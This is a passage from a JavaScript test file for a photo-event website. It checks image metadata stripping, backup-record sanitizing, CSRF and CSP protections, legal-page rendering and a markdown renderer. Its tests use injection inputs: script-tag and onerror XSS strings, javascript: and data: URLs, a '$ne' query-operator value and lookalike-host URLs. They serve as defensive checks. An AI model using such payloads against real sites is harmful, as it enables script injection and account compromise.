    expect(r.format).toBe('gif');
    expect(r.base64).toBe(b64);
  });


  it('zeroes the EXIF item of a HEIC in place, keeping every offset valid', () => {
    const original = heifFixture();
    const { base64, stripped, format } = stripImageMetadata(base64FromBytes(original));
    expect(stripped).toBe(true);
    expect(format).toBe('heic');

    const out = bytesFromBase64(base64);
    const text = new TextDecoder('latin1').decode(out);
    expect(text).not.toContain('GPSLatitude');
    expect(text).not.toContain('Exif\0\0');
    // Mesmo tamanho: é o que mantém válidos os deslocamentos do `iloc` — a
    // razão de zerar em vez de podar.
    expect(out.length).toBe(original.length);
    // O contêiner continua de pé e os bytes da imagem saem intactos.
    expect(text).toContain('ftypheic');
    expect(text).toContain('iloc');
    expect(Array.from(out.slice(-4))).toEqual([0x11, 0x22, 0x33, 0x44]);
  });

  it('zeroes the XMP item of an AVIF', () => {
    const xmp = '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF>GPS aqui</rdf:RDF></x:xmpmeta>';
    const original = heifFixture({ brand: 'avif', itemType: 'mime', payload: xmp });
    const { base64, stripped, format } = stripImageMetadata(base64FromBytes(original));
    expect(stripped).toBe(true);
    expect(format).toBe('avif');
    expect(new TextDecoder('latin1').decode(bytesFromBase64(base64))).not.toContain('xmpmeta');
  });

  it('refuses a HEIC whose metadata bytes it cannot reach', () => {
    // construction_method 2 = o item é montado a partir de outro item;
    // data_reference_index != 0 = os bytes estão em outro arquivo. Nos dois
    // casos não há o que zerar aqui, e afirmar "limpo" seria mentira.
    for (const variant of [{ construction: 2 }, { dataRef: 1 }]) {
      const r = stripImageMetadata(base64FromBytes(heifFixture(variant)));
      expect(r.stripped, JSON.stringify(variant)).toBe(false);
      expect(r.format).toBe('heic');
    }
  });

  it('refuses a HEIC that still carries an EXIF signature after the strip', () => {
    // Cópia do EXIF que nenhuma tabela declara — a varredura final é o que
    // separa "limpei o que a tabela dizia" de "este arquivo está limpo".
    const r = stripImageMetadata(base64FromBytes(heifFixture({
      extraMdat: [...'Exif\0\0GPSLatitude:-23.5505'].map(c => c.charCodeAt(0)),
    })));
    expect(r.stripped).toBe(false);
  });

  it('cleans a HEIC written by a real encoder, leaving the image bytes alone', () => {
    const original = bytesFromBase64(HEIC_REAL_B64);
    const { base64, stripped, format } = stripImageMetadata(HEIC_REAL_B64);
    expect(stripped, 'HEIC de codificador real tem de passar').toBe(true);
    expect(format).toBe('heic');

    const out = bytesFromBase64(base64);
    const text = new TextDecoder('latin1').decode(out);
    expect(out.length).toBe(original.length);
    expect(text).not.toContain('MARCA-SECRETA-iPhone'); // EXIF Make
    expect(text).not.toContain('MODELO-SECRETO');       // EXIF Model
    expect(text).not.toContain('SEGREDO-XMP');
    expect(text).not.toContain('<x:xmpmeta');

    // Faixas da tabela `iloc` deste arquivo: item 1 imagem, item 2 EXIF, item 3 XMP.
    const [IMG, EXIF, XMP] = [[556, 585], [585, 785], [785, 1023]];
    expect(Array.from(out.subarray(...IMG)), 'os bytes da imagem não podem ser tocados')
      .toEqual(Array.from(original.subarray(...IMG)));
    // Onde havia EXIF fica um EXIF VÁLIDO E VAZIO: cabeçalho TIFF, zero
    // entradas. Zerar tudo faria um leitor que pede o EXIF receber lixo.
    expect(Array.from(out.subarray(EXIF[0], EXIF[0] + 18)))
      .toEqual([0, 0, 0, 0, 0x4D, 0x4D, 0, 0x2A, 0, 0, 0, 8, 0, 0, 0, 0, 0, 0]);
    expect(out.subarray(EXIF[0] + 18, EXIF[1]).every(b => b === 0)).toBe(true);
    expect(out.subarray(...XMP).every(b => b === 0)).toBe(true);
  });

  it('cleans a GIF written by a real encoder, keeping every frame', () => {
    const original = bytesFromBase64(GIF_REAL_B64);
    const { base64, stripped } = stripImageMetadata(GIF_REAL_B64);
    expect(stripped).toBe(true);

    const out = bytesFromBase64(base64);
    const text = new TextDecoder('latin1').decode(out);
    expect(text).not.toContain('COMENTARIO-SECRETO');
    expect(text).not.toContain('NETSCAPE2.0'); // o preço declarado: o loop sai junto
    // Os quadros (que vêm depois das extensões removidas) saem byte a byte
    // iguais. O cabeçalho é assinatura + descritor de tela + tabela global de
    // cores, cujo tamanho está declarado no byte de flags.
    const cabecalho = 13 + (original[10] & 0x80 ? 3 * (1 << ((original[10] & 0x07) + 1)) : 0);
    const removido = original.length - out.length;
    expect(removido).toBeGreaterThan(0);
    expect(Array.from(out.subarray(cabecalho)))
      .toEqual(Array.from(original.subarray(cabecalho + removido)));
    expect(out[out.length - 1]).toBe(0x3B);
  });

  it('refuses a HEIC that carries an image sequence (moov)', () => {
    // `moov` traz outra árvore de metadado (udta, meta por track) que este
    // parser não percorre.
    const r = stripImageMetadata(base64FromBytes(heifFixture({
      extraTopBoxes: box('moov', [0, 0, 0, 0]),
    })));
    expect(r.stripped).toBe(false);
  });

  it('zeroes a top-level uuid box, where XMP also hides', () => {
    const uuid = box('uuid', [...new Array(16).fill(7), ...[...'<?xpacket begin="" ?>GPS'].map(c => c.charCodeAt(0))]);
    const out = stripImageMetadata(base64FromBytes(heifFixture({ extraTopBoxes: uuid })));
    expect(out.stripped).toBe(true);
    expect(new TextDecoder('latin1').decode(bytesFromBase64(out.base64))).not.toContain('xpacket');
  });

  // -------------------------------------------------------------------------
  // GIF — metadado vive nas extensões de comentário/aplicação/texto.
  // -------------------------------------------------------------------------
  function gifFixture(blocks) {
    return new Uint8Array([
      ...ascii('GIF89a'),
      ...u16(1), ...u16(1), 0x00, 0x00, 0x00, // tela lógica, sem tabela global
      ...blocks,
      0x3B,
    ]);
  }
  const subBlocks = data => [data.length, ...data, 0];
  const imageBlock = [0x2C, ...u16(0), ...u16(0), ...u16(1), ...u16(1), 0x00, 0x02, ...subBlocks([0x44, 0x55])];

  it('drops comment and application extensions from a GIF, keeping the frames', () => {
    const original = gifFixture([
      0x21, 0xFE, ...subBlocks(ascii('GPS: -23.5505')),                 // comentário
      // Application Extension: bloco fixo de 11 bytes (identificador +
      // código de autenticação) e só então os sub-blocos de dados.
      0x21, 0xFF, 11, ...ascii('XMP DataXMP'), ...subBlocks(ascii('<x:xmpmeta/>')),
      0x21, 0xF9, ...subBlocks([0x00, 0x00, 0x00, 0x00]),               // controle gráfico: fica
      ...imageBlock,
    ]);
    const { base64, stripped, format } = stripImageMetadata(base64FromBytes(original));
    expect(stripped).toBe(true);
    expect(format).toBe('gif');

    const out = bytesFromBase64(base64);
    const text = new TextDecoder('latin1').decode(out);
    expect(text).not.toContain('GPS: -23.5505');
    expect(text).not.toContain('xmpmeta');
    expect(out.length).toBeLessThan(original.length);
    // Cabeçalho, extensão de controle gráfico, quadro e terminador continuam lá.
    expect(text.slice(0, 6)).toBe('GIF89a');
    expect(Array.from(out).join(',')).toContain([0x21, 0xF9].join(','));
    expect(Array.from(out).join(',')).toContain([0x44, 0x55].join(','));
    expect(out[out.length - 1]).toBe(0x3B);
  });

  it('walks past a local colour table instead of losing sync', () => {
    // Tabela local de cores tem tamanho declarado no byte de flags do quadro;
    // ignorá-la faria o parser ler pixel como se fosse bloco.
    const withLct = [
      0x2C, ...u16(0), ...u16(0), ...u16(1), ...u16(1), 0x80, // flags: LCT de 2 entradas
      1, 2, 3, 4, 5, 6,
      0x02, ...subBlocks([0x66]),
    ];
    const r = stripImageMetadata(base64FromBytes(gifFixture([
      0x21, 0xFE, ...subBlocks(ascii('some o comentário')),
      ...withLct,
    ])));
    expect(r.stripped).toBe(true);
    const text = new TextDecoder('latin1').decode(bytesFromBase64(r.base64));
    expect(text).not.toContain('some o');
    expect(Array.from(bytesFromBase64(r.base64))).toEqual(expect.arrayContaining([1, 2, 3, 4, 5, 6, 0x66]));
  });

  it('never throws or truncates on malformed input', () => {
    for (const junk of ['', 'not-base64!!', base64FromBytes(new Uint8Array([0xFF, 0xD8, 0xFF]))]) {
      const r = stripImageMetadata(junk);
      expect(r).toHaveProperty('base64');
      expect(r.stripped).toBe(false);
    }
  });
});

// ---------------------------------------------------------------------------
describe('sanitizeRestoredRequest', () => {
  it('keeps a well-formed record', () => {
    const clean = sanitizeRestoredRequest({
      id: 'abcdef01', eventSlug: 'casamento', eventTitle: 'Casamento',
      method: 'number', value: '42', email: 'a@b.c', phone: '11999999999',
      resolved: true, createdAt: '2026-01-01T00:00:00Z',
    });
    expect(clean.id).toBe('abcdef01');
    expect(clean.resolved).toBe(true);
    expect(clean.email).toBe('a@b.c');
  });

  it('drops records that cannot be deduplicated or resolved', () => {
    expect(sanitizeRestoredRequest(null)).toBeNull();
    expect(sanitizeRestoredRequest('uma string')).toBeNull();
    expect(sanitizeRestoredRequest([])).toBeNull();
    expect(sanitizeRestoredRequest({ email: 'a@b.c' })).toBeNull();       // sem id
    expect(sanitizeRestoredRequest({ id: { $ne: null } })).toBeNull();     // id não-string
    expect(sanitizeRestoredRequest({ id: 'NÃO-HEX' })).toBeNull();
  });

  it('discards unknown keys and wrong-typed values instead of passing them through', () => {
    const clean = sanitizeRestoredRequest({
      id: 'ab12', email: { toString: 'objeto onde o template espera string' },
      campoInventado: 'x', fileBase64: 'AAAA',
    });
    expect(clean.email).toBeUndefined();
    expect(clean.campoInventado).toBeUndefined();
    // O binário nunca volta para o KV, mesmo vindo no arquivo.
    expect(clean.fileBase64).toBeNull();
  });

  it('truncates over-long strings', () => {
    const clean = sanitizeRestoredRequest({ id: 'ab12', message: 'x'.repeat(5000) });
    expect(clean.message.length).toBe(1000);
  });
});

// ---------------------------------------------------------------------------
// Portão de CSRF no dispatcher
// ---------------------------------------------------------------------------
// A checagem de origem vive antes do roteamento de propósito: o modo de falha
// desse controle é o esquecimento, e uma rota nova escrita daqui a um ano não
// pode depender de alguém lembrar de chamá-lo. Estes testes vão pelo
// `fetch()` de verdade, não pela função auxiliar, para provar que o portão
// está no caminho e não só disponível.
describe('CSRF no dispatcher', () => {
  function kv(initial = {}) {
    const store = new Map(Object.entries(initial));
    return {
      async get(k) { return store.has(k) ? store.get(k) : null; },
      async put(k, v) { store.set(k, v); },
      async delete(k) { store.delete(k); },
      async list({ prefix = '' } = {}) {
        return { keys: [...store.keys()].filter(k => k.startsWith(prefix)).map(name => ({ name })), list_complete: true };
      },
    };
  }
  const ctx = { waitUntil: () => {} };
  const post = (path, headers = {}) => new Request(`https://fotos.lucafchala.com${path}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', ...headers },
    body: '{}',
  });

  it('blocks cross-site writes before any handler runs', async () => {
    for (const path of ['/api/events', '/api/suporte', '/api/drive-link', '/dashboard/login', '/api/backup/restore']) {
      const res = await worker.fetch(post(path, { 'Sec-Fetch-Site': 'cross-site' }), { FOTOS: kv() }, ctx);
      expect(res.status, path).toBe(403);
    }
  });

  it('blocks same-site writes, which the SameSite=Strict cookie alone allowed', async () => {
    const res = await worker.fetch(post('/api/events', { 'Sec-Fetch-Site': 'same-site' }), { FOTOS: kv() }, ctx);
    expect(res.status).toBe(403);
  });

  it('lets same-origin writes through to the handler (401 here, not 403)', async () => {
    // 401 significa que a requisição CHEGOU ao handler e foi barrada pela
    // autenticação — ou seja, o portão de CSRF deixou passar como devia.
    const res = await worker.fetch(post('/api/events', { 'Sec-Fetch-Site': 'same-origin' }), { FOTOS: kv() }, ctx);
    expect(res.status).toBe(401);
  });

  it('never blocks reads', async () => {
    const res = await worker.fetch(
      new Request('https://fotos.lucafchala.com/robots.txt', { headers: { 'Sec-Fetch-Site': 'cross-site' } }),
      { FOTOS: kv() }, ctx);
    expect(res.status).toBe(200);
  });

  it('ships the security headers on public pages and on error pages alike', async () => {
    // Uma página 404 sem nosniff/X-Frame-Options continua sendo conteúdo
    // servido pela nossa origem.
    for (const path of ['/', '/__nao_existe__']) {
      const res = await worker.fetch(new Request(`https://fotos.lucafchala.com${path}`), { FOTOS: kv() }, ctx);
      expect(res.headers.get('X-Content-Type-Options'), path).toBe('nosniff');
      expect(res.headers.get('X-Frame-Options'), path).toBe('DENY');
      expect(res.headers.get('Content-Security-Policy'), path).toMatch(/frame-ancestors 'none'/);
      expect(res.headers.get('Strict-Transport-Security'), path).toMatch(/max-age=/);
    }
  });

  it('binds the nonce in the CSP header to the one in the markup', async () => {
    // Um nonce no HTML que não bate com o do cabeçalho equivale a não ter nonce
    // nenhum — e agora, com a estrita aplicada, é a página sem script.
    const res = await worker.fetch(new Request('https://fotos.lucafchala.com/'), { FOTOS: kv() }, ctx);
    const headerNonce = res.headers.get('Content-Security-Policy').match(/'nonce-([A-Za-z0-9_-]+)'/)[1];
    expect(await res.text()).toContain(`nonce="${headerNonce}"`);
    // Um cabeçalho só: a Report-Only saiu com a virada (#126).
    expect(res.headers.get('Content-Security-Policy-Report-Only')).toBeNull();
  });

  it('serves the strict policy on every page type, and every <script> carries the header nonce', async () => {
    // O elo que o teste das páginas renderizadas (rendered-pages) não vê: o
    // nonce que o roteador gera é o MESMO que ele passa ao template e ao
    // cabeçalho. Um template chamado sem o nonce — ou com `''` — emitiria
    // `nonce=""`, e o browser barraria todo script da página.
    const evento = {
      id: 'e1', slug: 'evento', title: 'Evento', accessType: 'public', driveUrl: 'https://drive.google.com/x',
      visible: true, comingSoon: false, photos: ['https://lh3.googleusercontent.com/d/AAA'], thumbnailUrl: '',
      date: '2026-01-15', photosAlert: { active: false, addedAt: null, expiresAfterHours: 24 },
    };
    const paginas = ['/', '/evento', '/suporte', '/sobre', '/privacidade', '/termos', '/legal', '/equipamentos',
      '/legal/seguranca-da-informacao', '/dashboard', '/__nao_existe__'];
    for (const path of paginas) {
      // `admin_password` qualquer: sem ele o /dashboard responde "não configurado".
      const env = withDurableObjects({ FOTOS: kv({ events: JSON.stringify([evento]), admin_password: 'pbkdf2:1:00:00' }) });
      const res = await worker.fetch(new Request(`https://fotos.lucafchala.com${path}`), env, ctx);
      const csp = res.headers.get('Content-Security-Policy') || '';
      const scriptSrc = diretivaDa(csp, 'script-src');
      expect(scriptSrc, `${path}: script-src`).toContain("'self'");
      expect(scriptSrc, `${path}: sem unsafe-inline`).not.toContain("'unsafe-inline'");
      expect(res.headers.get('Content-Security-Policy-Report-Only'), `${path}: sem Report-Only`).toBeNull();
      const nonceDoCabecalho = scriptSrc.match(/'nonce-([A-Za-z0-9_-]+)'/)?.[1] ?? null;
      const scripts = [...(await res.text()).matchAll(/<script\b[^>]*>/gi)].map(m => m[0]);
      if (!nonceDoCabecalho) {
        // Página de erro: sem nonce na política, tem de ser sem script.
        expect(scripts, `${path}: script numa página sem nonce`).toEqual([]);
        continue;
      }
      // As páginas estáticas (termos, privacidade…) recebem o nonce no cabeçalho
      // mas não têm script; nas que têm, sem script o teste valeria nada.
      if (['/', '/evento', '/suporte', '/dashboard'].includes(path)) {
        expect(scripts.length, `${path}: a página tem script, o teste valeria nada sem ele`).toBeGreaterThan(0);
      }
      for (const tag of scripts) expect(tag, `${path}: script sem o nonce do cabeçalho`).toContain(`nonce="${nonceDoCabecalho}"`);
    }
  });

  it('gives every response a fresh nonce', async () => {
    const get = async () => (await worker.fetch(
      new Request('https://fotos.lucafchala.com/'), { FOTOS: kv() }, ctx
    )).headers.get('Content-Security-Policy').match(/'nonce-([A-Za-z0-9_-]+)'/)[1];
    expect(await get()).not.toBe(await get());
  });
});

describe('CSP sem nonce (páginas de erro)', () => {
  it('omits the nonce source instead of emitting an empty one', () => {
    // `'nonce-'` vazio é sintaticamente inválido: o browser descarta o token e
    // a política passa a valer por acidente, não por intenção. Páginas de erro
    // não têm script, então a fonte simplesmente não aparece.
    const csp = contentSecurityPolicy('');
    expect(csp).not.toContain("'nonce-'");
    expect(csp).toContain("script-src 'self' https://challenges.cloudflare.com");
    // O resto da política continua inteiro numa página de erro.
    expect(csp).toContain("frame-ancestors 'none'");
    expect(csp).toContain("object-src 'none'");
  });
});

// ---------------------------------------------------------------------------
describe('Central de Transparência (/legal)', () => {
  function kv() {
    const store = new Map([['events', '[]']]);
    return { async get(k) { return store.has(k) ? store.get(k) : null; }, async put(k, v) { store.set(k, v); },
      async delete(k) { store.delete(k); }, async list() { return { keys: [], list_complete: true }; } };
  }
  const ctx = { waitUntil: () => {} };
  const get = p => worker.fetch(new Request('https://fotos.lucafchala.com' + p), { FOTOS: kv() }, ctx);

  it('serves the hub at /legal and at /compliance', async () => {
    for (const p of ['/legal', '/compliance']) {
      const res = await get(p);
      expect(res.status, p).toBe(200);
      expect(res.headers.get('Content-Type'), p).toMatch(/text\/html/);
    }
  });

  it('renders no unresolved template values', async () => {
    // A página é montada por template string a partir de constantes. Um nome
    // errado numa interpolação não quebra nada — só imprime "undefined" no meio
    // de uma página institucional, que é o pior lugar para isso acontecer.
    const body = await (await get('/legal')).text();
    expect(body).not.toContain('undefined');
    expect(body).not.toContain('[object');
    expect(body).not.toContain('${');
  });

  it('keeps the mandatory legal documents one click away', async () => {
    // O rodapé passou a ter um único link "Legal" no lugar de "Privacidade" e
    // "Termos". Isso só é aceitável enquanto esta página realmente levar aos
    // dois — se um deles sumir daqui, ele fica inalcançável pelo rodapé.
    const body = await (await get('/legal')).text();
    expect(body).toContain('href="/privacidade"');
    expect(body).toContain('href="/termos"');
    expect(body).toContain('privacidade@lucafchala.com');
    expect(body).toContain('security@lucafchala.com');
    expect(body).toContain('gov.br/anpd');
  });

  it('pins the Terms version it advertises to the one actually in force', async () => {
    // A página anuncia a versão dos Termos. Se ela ficar para trás de
    // TERMS_VERSION, o site passa a exibir publicamente um número errado sobre
    // o texto que as pessoas aceitaram.
    const body = await (await get('/legal')).text();
    expect(body).toContain(TERMS_VERSION);
  });

  it('dates the privacy policy exactly as the policy dates itself', async () => {
    // As duas datas eram escritas à mão, uma em cada página, e já divergiram
    // no ar: a Central com 23 de dezembro, a política com 24 (6.18.4).
    const data = /<p class="updated">Atualizada em (\d{1,2} de \S+ de \d{4})<\/p>/.exec(await (await get('/privacidade')).text())?.[1] ?? '';
    expect(data).toMatch(/\d{4}$/);
    const central = await (await get('/legal')).text();
    expect(central).toContain(`<span class="card-foot">ATUALIZADA EM ${data.toUpperCase()}</span>`);
    // E a da própria Central nunca é mais velha que a dos documentos dela.
    const termos = /<p class="updated">Atualizados em (\d{1,2} de \S+ de \d{4})<\/p>/.exec(await (await get('/termos')).text())?.[1];
    expect([data, termos].map(d => `<span class="chip">Atualizada em ${d}</span>`).some(c => central.includes(c))).toBe(true);
  });

  it('is reachable from the footer of every public page', async () => {
    for (const p of ['/', '/privacidade', '/termos', '/sobre', '/suporte', '/equipamentos', '/legal']) {
      const body = await (await get(p)).text();
      expect(body, p).toContain('href="/legal" class="legal-link"');
    }
  });

  it('is listed in the sitemap', async () => {
    expect(await (await get('/sitemap.xml')).text()).toContain('/legal</loc>');
  });
});

// ---------------------------------------------------------------------------
describe('token de formulário pré-envelhecido', () => {
  it('lets a corrected resubmission through immediately', async () => {
    // Cenário real: a pessoa esquece de marcar o consentimento, leva o erro,
    // marca e clica de novo em dois segundos. Sem o pré-envelhecimento ela
    // levaria "envio rápido demais" por cima do primeiro erro — atrito criado
    // pela própria defesa anti-bot.
    const preAged = await signToken(SECRET, {
      purpose: 'form', scope: 'suporte',
      ttlSecs: FORM_TOKEN_TTL_SECS - FORM_TOKEN_MIN_AGE_SECS,
    });
    const r = await verifyToken(SECRET, preAged, {
      purpose: 'form', scope: 'suporte',
      ttlSecs: FORM_TOKEN_TTL_SECS, minAgeSecs: FORM_TOKEN_MIN_AGE_SECS,
    });
    expect(r.ok).toBe(true);
  });

  it('still stops an instant first submission', async () => {
    // O piso continua valendo para o token normal — é o primeiro envio que ele
    // existe para filtrar.
    const fresh = await signToken(SECRET, { purpose: 'form', scope: 'suporte', ttlSecs: FORM_TOKEN_TTL_SECS });
    const r = await verifyToken(SECRET, fresh, {
      purpose: 'form', scope: 'suporte',
      ttlSecs: FORM_TOKEN_TTL_SECS, minAgeSecs: FORM_TOKEN_MIN_AGE_SECS,
    });
    expect(r.ok).toBe(false);
    expect(r.reason).toBe('too-fast');
  });
});

// ---------------------------------------------------------------------------
// O Turnstile é de uso único e toda página já pede outro depois de uma recusa.
// "Recarregue" era o conselho errado: apagava a selfie, a lista de arquivos ou o
// texto que a pessoa acabara de preencher.
describe('recusa do Turnstile: a mensagem não manda recarregar', () => {
  it('em toda rota que confere', () => {
    let achadas = 0;
    for (const arquivo of readdirSync(new URL('../src/', import.meta.url)).filter(f => /^rota-.*\.js$/.test(f))) {
      const fonte = readFileSync(new URL(`../src/${arquivo}`, import.meta.url), 'utf8');
      for (const depois of fonte.split('verifyTurnstile(').slice(1)) {
        const frase = /'([^']*verificação de segurança[^']*)'/i.exec(depois.slice(0, 260))?.[1];
        if (!frase) continue;
        achadas++;
        expect(frase, arquivo).not.toMatch(/recarregue/i);
      }
    }
    expect(achadas).toBeGreaterThanOrEqual(8);
  });
});

// ---------------------------------------------------------------------------
describe('markdown dos documentos legais', () => {
  it('escapes HTML before applying any formatting', () => {
    // A regra do renderizador: escapar primeiro, formatar depois. Se a ordem
    // inverter, uma tag no markdown vira uma tag no HTML — que é exatamente
    // como sanitizadores de markdown costumam falhar.
    const { html } = renderMarkdown('<script>alert(1)</script> e <img src=x onerror=alert(1)>');
    // O que importa é que nenhuma TAG sobreviva. A sequência "onerror=" continua
    // aparecendo — como texto visível dentro de `&lt;img …&gt;`, inerte. Exigir
    // que a substring suma seria testar a coisa errada e levaria a "consertar"
    // um comportamento correto.
    expect(html).not.toContain('<script');
    expect(html).not.toContain('<img');
    expect(html).toContain('&lt;script&gt;');
    expect(html).toContain('&lt;img src=x onerror=alert(1)&gt;');
  });

  it('never emits a link to GitHub', () => {
    // Regra do site: só o link de código-fonte do rodapé leva ao GitHub. O
    // rótulo sobrevive como texto; o link some.
    const { html } = renderMarkdown('veja o [repositório](https://github.com/lucafchala/fotos)');
    expect(html).not.toContain('github.com');
    expect(html).toContain('repositório');
    expect(html).not.toContain('<a ');
  });

  it('never emits a link to GitHub hidden behind %XX', () => {
    const { html } = renderMarkdown('[x](https://gith%75b.com/lucafchala/fotos)');
    expect(html).not.toContain('<a ');
    expect(html).not.toMatch(/gith%75b/i);
  });

  it('rewrites sibling document links to site routes', () => {
    expect(renderMarkdown('[ROPA](./ROPA.md)').html).toContain('href="/legal/registro-de-operacoes"');
    expect(renderMarkdown('[Segurança](../../SECURITY.md)').html).toContain('href="/legal/politica-de-seguranca"');
  });

  it('demotes links to repo files that are not published', () => {
    // ./TODO.md e ../../LEGAL.md não têm página. Um href para eles seria um
    // link quebrado numa página institucional.
    for (const src of ['[TODO](./TODO.md)', '[Legal](../../LEGAL.md)', '[código](../../src/ui/privacy.js)']) {
      expect(renderMarkdown(src).html).not.toContain('<a ');
    }
  });

  it('rejects script-executing schemes', () => {
    expect(resolveDocHref('javascript:alert(1)')).toBeNull();
    expect(resolveDocHref('data:text/html,<script>')).toBeNull();
    expect(resolveDocHref('http://inseguro.example')).toBeNull();
  });

  it('makes absolute site URLs relative', () => {
    expect(resolveDocHref('https://fotos.lucafchala.com/privacidade')).toBe('/privacidade');
    expect(resolveDocHref('https://fotos.lucafchala.com')).toBe('/');
    expect(resolveDocHref('https://fotos.lucafchala.com/legal?x=1#topo')).toBe('/legal?x=1#topo');
  });

  // O reconhecimento de "é o nosso site" já foi um `startsWith` na URL inteira.
  // Os dois casos abaixo passam por esse teste e são hosts de outra pessoa: o
  // primeiro é um subdomínio de exemplo.com, o segundo usa o nosso nome como
  // userinfo antes do @. Ambos sairiam fatiados em algo que o navegador leria
  // como caminho relativo — o link levaria a lugar nenhum na melhor hipótese, e
  // a lógica que confunde host com prefixo de string é a mesma que, em outro
  // ponto do código, vira redirecionamento aberto.
  it('does not mistake a lookalike host for the site itself', () => {
    expect(resolveDocHref('https://fotos.lucafchala.com.exemplo.com/x'))
      .toBe('https://fotos.lucafchala.com.exemplo.com/x');
    expect(resolveDocHref('https://fotos.lucafchala.com@exemplo.com/x'))
      .toBe('https://fotos.lucafchala.com@exemplo.com/x');
    expect(resolveDocHref('https://fotos.lucafchala.com.exemplo.com/x')).not.toMatch(/^[/.]/);
  });

  it('drops targets that are not URLs at all', () => {
    expect(resolveDocHref('../../src/ui/privacy.js')).toBeNull();
    expect(resolveDocHref('./nao-mapeado.md')).toBeNull();
  });

  // O destino chega escapado e precisa ser desescapado para ser analisado.
  // Feito em passadas encadeadas, `&amp;quot;` viraria `&quot;` na primeira e
  // aspas de verdade na segunda — o caractere que fecha o atributo href. Aqui
  // o texto literal `&quot;` tem de sobreviver como texto.
  it('unescapes the link target exactly once', () => {
    // O invariante é ida e volta: o destino publicado, desescapado UMA vez,
    // tem de ser byte a byte o que o documento escreveu. Com o desescape em
    // passadas encadeadas, `&amp;quot;` perdia uma camada a mais e o destino
    // ganhava uma aspa que ninguém escreveu.
    const alvo = 'https://exemplo.com/?a=&quot;&amp;quot;b';
    const { html } = renderMarkdown(`[x](${alvo})`);
    const href = html.match(/href="([^"]*)"/)[1];
    const tabela = { '&amp;': '&', '&quot;': '"', '&#x27;': "'", '&lt;': '<', '&gt;': '>' };
    expect(href.replace(/&(?:amp|quot|#x27|lt|gt);/g, m => tabela[m])).toBe(alvo);

    // E o atributo continua fechando onde deve: um href só, e nada de atributo
    // extra nascido de uma aspa solta.
    expect([...html.matchAll(/href="/g)]).toHaveLength(1);
    expect(html).not.toMatch(/<a [^>]*\son\w+=/i);
  });

  it('keeps external https links, marked safe', () => {
    const { html } = renderMarkdown('[ANPD](https://www.gov.br/anpd/)');
    expect(html).toContain('href="https://www.gov.br/anpd/"');
    expect(html).toContain('rel="noopener noreferrer"');
  });

  it('renders the structures the documents actually use', () => {
    const { html, toc } = renderMarkdown([
      '## Uma seção', '', 'Texto com **negrito** e `código`.', '',
      '| Dado | Prazo |', '| --- | --- |', '| Consentimento | 5 anos |', '',
      '- item', '', '> ⚠️ Aviso **forte**', '', '```', 'npm run build', '```',
    ].join('\n'));
    expect(html).toContain('<h2 id="uma-secao">');
    expect(html).toContain('<strong>negrito</strong>');
    expect(html).toContain('<code>código</code>');
    expect(html).toContain('<table>');
    expect(html).toContain('<li>item</li>');
    expect(html).toContain('<blockquote>');
    expect(html).toContain('<pre tabindex="0"><code>npm run build</code></pre>');
    expect(toc).toEqual([{ id: 'uma-secao', level: 2, title: 'Uma seção' }]);
  });

  it('código entre crases é escapado uma vez só', () => {
    const { html } = renderMarkdown('rota `/galeria/<slug>` e `a && b`');
    expect(html).toContain('<code>/galeria/&lt;slug&gt;</code>');
    expect(html).toContain('<code>a &amp;&amp; b</code>');
  });
});

// ---------------------------------------------------------------------------
describe('páginas dos documentos legais', () => {
  function kv() {
    const store = new Map([['events', '[]']]);
    return { async get(k) { return store.has(k) ? store.get(k) : null; }, async put(k, v) { store.set(k, v); },
      async delete(k) { store.delete(k); }, async list() { return { keys: [], list_complete: true }; } };
  }
  const ctx = { waitUntil: () => {} };
  const get = p => worker.fetch(new Request('https://fotos.lucafchala.com' + p), { FOTOS: kv() }, ctx);

  it('serves every document at its own route', async () => {
    for (const doc of LEGAL_DOCS) {
      const res = await get('/legal/' + doc.slug);
      expect(res.status, doc.slug).toBe(200);
      const body = await res.text();
      expect(body, doc.slug).toContain(doc.title);
      expect(body, doc.slug).not.toContain('${');
      expect(body, doc.slug).not.toContain('undefined');
    }
  });

  it('lets the keyboard reach every box that scrolls, each table with its own name', () => {
    // Sem foco, quem usa teclado não via as últimas colunas; com o mesmo nome,
    // o leitor de tela não separa uma tabela da outra (6.18.4).
    const { html } = renderMarkdown([
      '## Prazos', '', '| | Foto |', '| --- | --- |', '| Dia | 1 |', '',
      '| A | B |', '| --- | --- |', '| 1 | 2 |', '',
      '> | C | D |', '> | --- | --- |', '> | 3 | 4 |', '',
      '```', 'comando comprido', '```',
    ].join('\n'));
    const nomes = [...html.matchAll(/<div class="table-wrap" tabindex="0" role="region" aria-label="([^"]+)">/g)].map(m => m[1]);
    expect(nomes).toEqual([1, 2, 3].map(n => `Tabela ${n}: Prazos (role para o lado)`));
    expect(html.match(/<table>/g)).toHaveLength(3);
    expect(html).toContain('<pre tabindex="0"><code>comando comprido</code></pre>');
    // Canto vazio do cabeçalho: <td>, e não um cabeçalho sem nome.
    expect(html).toContain('<thead><tr><td></td><th scope="col">Foto</th></tr></thead>');
  });

  it('keeps a list, or a command, inside the item it belongs to', () => {
    // Achatada, a lista de dentro fechava a de fora, e os passos seguintes do
    // plano de incidentes recomeçavam do 1 (6.18.4).
    const { html } = renderMarkdown([
      '1. Um', '2. Dois:', '   - a, que', '     continua', '   - b', '3. Três:', '   ```bash', '   npx x', '   ```', '4. Quatro',
    ].join('\n'));
    expect(html).toBe(
      '<ol><li>Um</li><li>Dois:<ul><li>a, que continua</li><li>b</li></ul></li>' +
      '<li>Três:<pre tabindex="0"><code>npx x</code></pre></li><li>Quatro</li></ol>'
    );
    // Uma linha em branco separa em duas listas; a numeração é a do documento.
    expect(renderMarkdown('1. Um\n\n2. Dois').html).toBe('<ol><li>Um</li></ol>\n<ol start="2"><li>Dois</li></ol>');
    // Cerca que não fecha: vai até o fim do texto, sem laço infinito.
    expect(renderMarkdown('- a\n  ```\n  b').html).toBe('<ul><li>a<pre tabindex="0"><code>b</code></pre></li></ul>');
  });

  it('drops the backslash that only escapes a markdown sign', () => {
    // A linha de assinatura dos modelos saía como "\\_\\_\\_".
    expect(renderMarkdown('Nome: \\_\\_\\_ e \\*sem itálico\\*').html).toBe('<p>Nome: ___ e *sem itálico*</p>');
    // No código a barra é do texto; e a barra não abre caminho para HTML.
    expect(renderMarkdown('`\\_` \\<b>').html).toBe('<p><code>\\_</code> \\&lt;b&gt;</p>');
    for (const doc of LEGAL_DOCS) expect(renderMarkdown(doc.markdown).html, doc.slug).not.toMatch(/\\_/);
  });

  it('drops a header row with nothing in it', () => {
